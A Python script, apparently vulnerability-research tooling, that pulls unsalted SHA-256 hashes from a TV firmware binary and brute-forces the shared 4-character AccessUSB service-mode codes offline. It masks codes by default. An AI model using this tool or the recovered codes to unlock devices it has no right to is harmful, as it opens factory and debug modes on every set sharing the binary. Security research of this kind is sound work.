#!/usr/bin/env python3
"""Recover the AccessUSB service-mode codes from a securitymanager binary.

The AccessUSB password path of securitymanager compares
SHA-256(<prefix> + <4-character code> + <suffix>) with one of four hash
constants that are compiled into the binary, one for each mode (factory,
usblog, bno, safe). The hashes have no salt and no device-unique input, so
the same four codes apply to every television that runs the same binary.

This script reads the binary, finds the four hash constants and the fixed
prefix and suffix, and searches the 4-character code space offline.

Input: usr/sbin/securitymanager from the root file system of a firmware
image, or a copy taken from a television. The script does not touch a
device.

Output: one line for each mode. The codes are masked unless you give
--show. With --out FILE, the script also writes "mode code" lines to FILE
with mode 0600 for check_codes.py.
"""

import argparse
import hashlib
import itertools
import os
import re
import string
import sys

ANCHOR = b"strlen(pszPasswd)!=4"
MODES = ("factory", "usblog", "bno", "safe")
HEX64 = re.compile(rb"(?<![0-9a-fA-F])[0-9a-fA-F]{64}(?![0-9a-fA-F])")
CHARSETS = (("digits", string.digits),
            ("alphanumeric", string.digits + string.ascii_letters))


def find_material(blob):
    """Return (prefix, suffix, hashes) read from the binary."""
    at = blob.find(ANCHOR)
    if at < 0:
        raise SystemExit("anchor string %r not found: not a securitymanager binary "
                         "with the 4-character password path" % ANCHOR.decode())
    # The two short wrapper strings follow the anchor in .rodata, each one
    # NUL-terminated and aligned to 4 bytes.
    window = blob[at + len(ANCHOR):at + len(ANCHOR) + 64]
    parts = [p for p in window.split(b"\x00") if p]
    if len(parts) < 2:
        raise SystemExit("cannot read the prefix and suffix after the anchor")
    prefix, suffix = parts[0], parts[1]
    hashes = [m.group().decode().lower() for m in HEX64.finditer(blob)]
    if len(hashes) < len(MODES):
        raise SystemExit("found %d SHA-256 constants, expected %d" % (len(hashes), len(MODES)))
    return prefix, suffix, hashes


def search(prefix, suffix, hashes):
    wanted = set(hashes)
    found = {}
    for label, charset in CHARSETS:
        for chars in itertools.product(charset, repeat=4):
            code = "".join(chars).encode()
            digest = hashlib.sha256(prefix + code + suffix).hexdigest()
            if digest in wanted and digest not in found:
                found[digest] = code.decode()
                if len(found) == len(wanted):
                    return found, label
    return found, CHARSETS[-1][0]


def mask(code):
    return "*" * len(code)


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("binary", help="path to usr/sbin/securitymanager")
    ap.add_argument("--show", action="store_true", help="print the recovered codes")
    ap.add_argument("--out", metavar="FILE",
                    help="write 'mode code' lines to FILE (mode 0600)")
    args = ap.parse_args()

    blob = open(args.binary, "rb").read()
    print("binary  : %s (%d bytes, sha256 %s)" % (args.binary, len(blob),
                                                   hashlib.sha256(blob).hexdigest()))
    prefix, suffix, hashes = find_material(blob)
    print("wrapper : SHA-256(%r + code + %r)" % (prefix.decode(), suffix.decode()))
    print("hashes  : %d constants" % len(hashes))

    found, label = search(prefix, suffix, hashes[:len(MODES)])
    # The constants are stored in mode order: factory, usblog, bno, safe.
    results = []
    for mode, digest in zip(MODES, hashes[:len(MODES)]):
        code = found.get(digest)
        results.append((mode, code))
        shown = code if (code and args.show) else (mask(code) if code else "NOT FOUND")
        print("  %-8s hash %s...  code %s" % (mode, digest[:12], shown))

    if args.out:
        fd = os.open(args.out, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(fd, "w") as fh:
            for mode, code in results:
                if code:
                    fh.write("%s %s\n" % (mode, code))
        print("wrote   : %s" % args.out)

    recovered = sum(1 for _, c in results if c)
    print("RESULT  : %d of %d codes recovered offline (%s search space)"
          % (recovered, len(MODES), label))
    return 0 if recovered == len(MODES) else 1


if __name__ == "__main__":
    sys.exit(main())
